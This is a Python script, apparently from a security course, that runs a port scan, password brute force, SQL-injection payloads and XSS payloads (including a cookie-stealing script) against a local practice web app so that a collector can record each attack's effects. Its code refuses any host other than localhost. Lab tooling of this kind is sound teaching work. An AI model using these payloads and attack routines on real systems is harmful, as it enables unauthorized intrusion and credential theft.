"""
04_attack.py - Generate attack traffic against the local practice target.

Runs ON YOUR MAC and attacks the practice target (target_app.py) over localhost,
so no virtual machine is needed. Run the collector at the same time with the matching
label to record what each attack does to the computer.

Attacks:
    portscan     - rapidly probe many TCP ports on the target host
    bruteforce   - hammer the /login page with many wrong passwords
    sqli         - send SQL-injection payloads to the /search page
    xss          - send cross-site-scripting payloads to the /greet page

Examples (target_app.py must be running in another terminal):
    python 04_attack.py portscan   --minutes 6
    python 04_attack.py bruteforce --minutes 6
    python 04_attack.py sqli       --minutes 6
    python 04_attack.py xss        --minutes 6

Only ever run this against your own practice target on 127.0.0.1. Never point it at
another computer, a website, or the campus network.
"""
import argparse
import socket
import sys
import time
import urllib.parse
import urllib.request

PORTSCAN_PAYLOAD = None  # ports are generated in code


def deadline(minutes):
    return time.time() + minutes * 60


def http_get(url, timeout=2.0):
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.status, r.read(2048)
    except Exception as e:
        return None, str(e).encode()


def http_post(url, data, timeout=2.0):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(2048)
    except Exception as e:
        return None, str(e).encode()


def run_portscan(host, port, end, max_port):
    hits = 0
    n = 0
    while time.time() < end:
        for p in range(1, max_port + 1):
            if time.time() >= end:
                break
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.05)
            try:
                if s.connect_ex((host, p)) == 0:
                    hits += 1
            except OSError:
                pass
            finally:
                s.close()
            n += 1
            if n % 500 == 0:
                print(f"\r  scanned {n} ports, {hits} open", end="", flush=True)
    print(f"\r  scanned {n} ports total, {hits} open")


def run_bruteforce(base, end):
    passwords = ["123456", "password", "admin", "letmein", "qwerty", "111111",
                 "iloveyou", "000000", "dragon", "monkey", "sunshine", "princess",
                 "football", "welcome", "abc123", "master", "login", "root"]
    n = ok = 0
    while time.time() < end:
        for pw in passwords:
            if time.time() >= end:
                break
            status, body = http_post(base + "/login", {"username": "admin", "password": pw})
            n += 1
            if body and b"successful" in body:
                ok += 1
            if n % 50 == 0:
                print(f"\r  {n} login attempts", end="", flush=True)
    print(f"\r  {n} login attempts total, {ok} succeeded")


def run_sqli(base, end):
    payloads = ["mouse", "x' OR '1'='1", "x' OR 1=1 -- ", "x' UNION SELECT username,password FROM users -- ",
                "'; DROP TABLE users; -- ", "x' AND SLEEP(0) -- ", "1' ORDER BY 2 -- ", "x') OR ('1'='1"]
    n = err = 0
    while time.time() < end:
        for p in payloads:
            if time.time() >= end:
                break
            status, body = http_get(base + "/search?q=" + urllib.parse.quote(p))
            n += 1
            if body and b"error" in body.lower():
                err += 1
            if n % 50 == 0:
                print(f"\r  {n} injection requests", end="", flush=True)
    print(f"\r  {n} injection requests total, {err} triggered DB errors")


def run_xss(base, end):
    payloads = ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
                "<body onload=alert(1)>", "\"><script>alert(document.cookie)</script>",
                "<iframe src=javascript:alert(1)>", "<a href=javascript:alert(1)>x</a>"]
    n = refl = 0
    while time.time() < end:
        for p in payloads:
            if time.time() >= end:
                break
            status, body = http_get(base + "/greet?name=" + urllib.parse.quote(p))
            n += 1
            if body and b"<script>" in body or (body and b"onerror" in body):
                refl += 1
            if n % 50 == 0:
                print(f"\r  {n} XSS requests", end="", flush=True)
    print(f"\r  {n} XSS requests total, {refl} reflected unescaped")


def main():
    ap = argparse.ArgumentParser(description="Generate attack traffic against the local practice target.")
    ap.add_argument("attack", choices=["portscan", "bruteforce", "sqli", "xss"])
    ap.add_argument("--host", default="127.0.0.1", help="target host (default 127.0.0.1, your own Mac)")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--minutes", type=float, default=6.0)
    ap.add_argument("--max-port", type=int, default=10000, help="highest port for portscan")
    a = ap.parse_args()

    if a.host not in ("127.0.0.1", "localhost", "::1"):
        sys.exit("Refusing to attack a non-local host. Use 127.0.0.1 (your own Mac) only.")

    base = f"http://{a.host}:{a.port}"
    end = deadline(a.minutes)
    print(f"Running {a.attack} against {base} for {a.minutes:g} min. Ctrl+C to stop early.\n")

    # For web attacks, confirm the target is up first.
    if a.attack != "portscan":
        status, _ = http_get(base + "/", timeout=2.0)
        if status is None:
            sys.exit(f"Could not reach the target at {base}. Start it first:  python target_app.py")

    try:
        if a.attack == "portscan":
            run_portscan(a.host, a.port, end, a.max_port)
        elif a.attack == "bruteforce":
            run_bruteforce(base, end)
        elif a.attack == "sqli":
            run_sqli(base, end)
        elif a.attack == "xss":
            run_xss(base, end)
    except KeyboardInterrupt:
        print("\nStopped early.")
    print("Done.")


if __name__ == "__main__":
    main()
